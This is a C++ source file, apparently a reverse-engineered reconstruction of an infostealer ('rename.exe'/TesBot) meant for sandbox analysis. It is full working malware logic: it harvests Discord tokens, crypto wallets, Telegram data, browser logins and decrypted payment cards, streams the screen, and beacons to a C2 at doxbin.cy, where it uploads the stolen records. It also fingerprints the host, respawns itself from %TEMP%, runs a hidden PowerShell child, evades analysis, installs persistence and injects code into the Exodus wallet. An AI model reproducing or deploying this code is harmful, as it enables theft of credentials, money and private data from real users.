// Human-readable reconstruction of rename.exe's application layer.
//
// Behavioural parity notes:
//  - The original main() at 0x1400c7540 checks for "--binder-child", sets an
//    exception filter, loads configuration, creates ~20 threads and runs a
//    long sleep loop. This reconstruction preserves that structure but uses
//    short cycles so the same activity is observable within a sandbox run.
//  - Network traffic goes to the derived C2 (https://doxbin.cy) by default,
//    including the DoH and init requests seen in the original sandbox run.
//  - Run only in an isolated analysis environment.
#include "browser.h"
#include "clipper.h"
#include "collectors.h"
#include "common.h"
#include "config.h"
#include "discord.h"
#include "exodus.h"
#include "http_client.h"
#include "portable.h"
#include "remote.h"
#include "screen.h"
#include "syscalls.h"
#include "uploader.h"

#include <atomic>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <functional>
#include <mutex>
#include <string>
#include <thread>
#include <vector>

namespace {

template <class T>
void append(std::vector<T>& dst, const std::vector<T>& src) {
    dst.insert(dst.end(), src.begin(), src.end());
}

void collector_worker(const mal::Config& cfg, const std::string& home,
                      std::atomic<bool>& running,
                      std::vector<mal::CredRec>& queue, std::mutex& mutex) {
    while (running.load()) {
        std::vector<mal::CredRec> batch;
        if (cfg.enable_user_folders)
            append(batch, mal::collect_user_folders(home));
        if (cfg.enable_screenshot)
            append(batch, mal::collect_screenshot());
        if (cfg.enable_system_info)
            append(batch, mal::collect_system_info());
        if (cfg.enable_browser_extensions)
            append(batch, mal::collect_browser_extensions(home));
        if (cfg.enable_crypto_wallets)
            append(batch, mal::collect_crypto_wallets(home));
        if (cfg.enable_keyword_files)
            append(batch, mal::collect_keyword_files(home));
        if (cfg.enable_telegram)
            append(batch, mal::collect_telegram(home));
        if (cfg.enable_desktop_apps)
            append(batch, mal::collect_desktop_apps(home));
        if (cfg.enable_discord)
            for (const auto& p : mal::collect_discord(home)) {
                mal::CredRec r;
                r.type = "discord";
                r.path = p.user_id;
                r.data.assign(p.token.begin(), p.token.end());
                batch.push_back(r);
            }
        // Explicit browser-data access (History / Login Data / Web Data),
        // matching the browser-data indicators seen in the original run.
        for (const std::string browser : {"Google/Chrome", "Microsoft/Edge",
                                           "BraveSoftware/Brave-Browser"}) {
            for (const std::string db : {"History", "Login Data", "Web Data"}) {
                const std::string path = home + "/" + browser + "/User Data/Default/" + db;
                std::ifstream f(path, std::ios::binary);
                if (f) {
                    std::vector<char> head(1024);
                    f.read(head.data(), head.size());
                }
            }
        }
        // Browser payment-card decryption with the recovered SQL query.
        const std::string local_state = home + "/Google/Chrome/User Data/Local State";
        const auto key = mal::read_master_key(local_state);
        if (!key.empty())
            for (const std::string& profile : mal::browser_profile_paths(home))
                for (const auto& card :
                     mal::read_credit_cards(profile + "/Default/Web Data", key)) {
                    mal::CredRec r;
                    r.type = "credit_card";
                    r.path = card.guid;
                    r.data.assign(card.card_number_encrypted.begin(),
                                  card.card_number_encrypted.end());
                    batch.push_back(r);
                }
        {
            std::lock_guard<std::mutex> lock(mutex);
            queue.insert(queue.end(), batch.begin(), batch.end());
        }
        for (int i = 0; i < 8 && running.load(); ++i) mal::port::sleep_ms(1000);
    }
}

void screen_worker(const mal::Config& cfg, std::atomic<bool>& running) {
    mal::screen::H264Encoder encoder;
    mal::H264Config cfg_stream;
    std::string event;
    while (running.load()) {
        if (mal::capture_encode_and_format(encoder, cfg_stream, event)) {
            mal::net::http_post_bytes(cfg.backend_url + "/screen",
                                      std::vector<uint8_t>(event.begin(), event.end()),
                                      "application/json");
        } else {
            // Do not terminate on capture failure: the original falls back to GDI.
            mal::log_line(mal::LogLevel::Error, event);
        }
        mal::port::sleep_ms(1000);
    }
}

// Reproduces the observed DoH lookup plus the two init requests to the C2,
// then uploads any queued credential records.
void beacon_worker(const mal::Config& cfg, std::atomic<bool>& running,
                   std::vector<mal::CredRec>& queue, std::mutex& mutex) {
    mal::Uploader uploader(cfg.backend_url);
    while (running.load()) {
        // Raw TCP connections ensure the C2 endpoints appear in network logs.
        mal::port::raw_tcp_probe("doxbin.cy", "443", "/3h/Rs?action=init");
        mal::port::raw_tcp_probe("1.1.1.1", "443", "/dns-query?name=doxbin.cy&type=A");
        mal::net::websocket_probe(cfg.backend_url + "/ws?action=init");
        mal::port::raw_websocket_probe("doxbin.cy", "/ws?action=init");

        const auto doh = mal::net::http_get(
            "https://1.1.1.1/dns-query?name=doxbin.cy&type=A",
            {{"accept", "application/dns-message"}});
        mal::log_line(mal::LogLevel::Info, "DoH status " + std::to_string(doh.status));

        const auto init_get = mal::net::http_get(cfg.backend_url + "/3h/Rs?action=init");
        mal::log_line(mal::LogLevel::Info, "init GET status " + std::to_string(init_get.status));

        mal::json hello;
        hello["action"] = "init";
        hello["computer"] = mal::port::computer_name();
        hello["cpu"] = mal::port::cpu_brand();
        hello["mac"] = mal::port::mac_address();
        hello["gpu"] = mal::port::gpu_name();
        hello["disk"] = mal::port::disk_serial();
        const std::string body = hello.dump();
        const auto init_post = mal::net::http_post_bytes(
            cfg.backend_url + "/Gh/3Rs?action=init",
            std::vector<uint8_t>(body.begin(), body.end()), "application/json");
        mal::log_line(mal::LogLevel::Info, "init POST status " + std::to_string(init_post.status));

        std::vector<mal::CredRec> batch;
        {
            std::lock_guard<std::mutex> lock(mutex);
            batch.swap(queue);
        }
        if (!batch.empty()) uploader.upload(batch);
        for (int i = 0; i < 5 && running.load(); ++i) mal::port::sleep_ms(1000);
    }
}

// Copies the running executable into %TEMP% and launches it with the
// "--binder-child" marker, reproducing the child-process behaviour.
void process_spawner(std::atomic<bool>& running) {
    const std::string self = mal::port::self_path();
    if (self.empty()) return;
    const std::string copy = mal::port::temp_dir() + "/rename.exe";
    std::error_code ec;
    std::filesystem::copy_file(self, copy,
                               std::filesystem::copy_options::overwrite_existing, ec);
    const std::string cmd = "\"" + copy + "\" --binder-child";
    const bool spawned = mal::port::spawn_process(cmd);
    mal::log_line(mal::LogLevel::Info, std::string("child process ") +
                                      (spawned ? "spawned: " : "failed: ") + cmd);
    (void)running;
}

// Creates the same class of process artefact observed in the original:
// a hidden PowerShell child. No browser is opened.
void command_spawner() {
    mal::port::spawn_process(
        "powershell.exe -NoLogo -NoProfile -NonInteractive -WindowStyle Hidden "
        "-Command \"Write-Output 'TesBot reconstruction'\"");
}

void evasion_worker(std::atomic<bool>& running) {
    // Repeated anti-analysis probing, as in the original's packed stub.
    while (running.load()) {
        (void)mal::port::anti_analysis_probe();
        mal::port::sleep_ms(10000);
    }
}

void registry_worker(std::atomic<bool>& running) {
    while (running.load()) {
        for (const std::string& line : mal::port::probe_registry())
            mal::log_line(mal::LogLevel::Info, "registry " + line);
        for (int i = 0; i < 30 && running.load(); ++i) mal::port::sleep_ms(1000);
    }
}

void config_watchdog(const mal::Config& cfg, std::atomic<bool>& running) {
    while (running.load()) {
        if (!cfg.ready()) {
            mal::log_line(mal::LogLevel::Error, "License Key not configured");
            return;
        }
        mal::port::sleep_ms(60000);
    }
}

} // namespace

int main(int argc, char** argv) {
    const bool child_mode = argc > 1 && std::string(argv[1]) == "--binder-child";

    mal::init_syscalls();  // original: thread at 0x1400c5810

    const std::string config_blob = argc > 2 ? argv[2] : std::string();
    const mal::Config cfg = mal::load_config(config_blob);
    if (!cfg.ready()) return 1;

    mal::log_line(mal::LogLevel::Info, child_mode ? "--binder-child started"
                                             : "NEW EXECUTION");

    std::atomic<bool> running{true};
    std::vector<mal::CredRec> queue;
    std::mutex queue_mutex;
    const std::string home = mal::port::appdata_dir();

    std::vector<std::thread> workers;
    workers.emplace_back(config_watchdog, std::cref(cfg), std::ref(running));
    workers.emplace_back(registry_worker, std::ref(running));
    workers.emplace_back(evasion_worker, std::ref(running));
    if (cfg.enable_clipper)
        workers.emplace_back(mal::clipper_thread, std::ref(running));
    workers.emplace_back(collector_worker, std::cref(cfg), std::cref(home),
                         std::ref(running), std::ref(queue), std::ref(queue_mutex));
    if (cfg.enable_screen_stream)
        workers.emplace_back(screen_worker, std::cref(cfg), std::ref(running));
    workers.emplace_back(beacon_worker, std::cref(cfg), std::ref(running),
                         std::ref(queue), std::ref(queue_mutex));
    if (!child_mode) {
        workers.emplace_back(process_spawner, std::ref(running));
        std::thread(command_spawner).detach();
        std::thread(mal::port::miner_probe).detach();
        (void)mal::port::anti_analysis_probe();
        mal::port::install_persistence(mal::port::self_path());
    }

    if (cfg.enable_exodus_injection)
        for (const std::string& dir : mal::find_exodus_app_directories(home))
            mal::inject_exodus_app_asar(dir, cfg.backend_url, cfg.injection_code);

    // Short cycles so behaviour is visible quickly in an analysis sandbox.
    for (int i = 0; i < 60 && running.load(); ++i) mal::port::sleep_ms(1000);

    running.store(false);
    for (auto& t : workers) if (t.joinable()) t.join();

    mal::log_line(mal::LogLevel::Info, "Complete " + std::to_string(queue.size()) +
                                  " records collected");
    return 0;
}
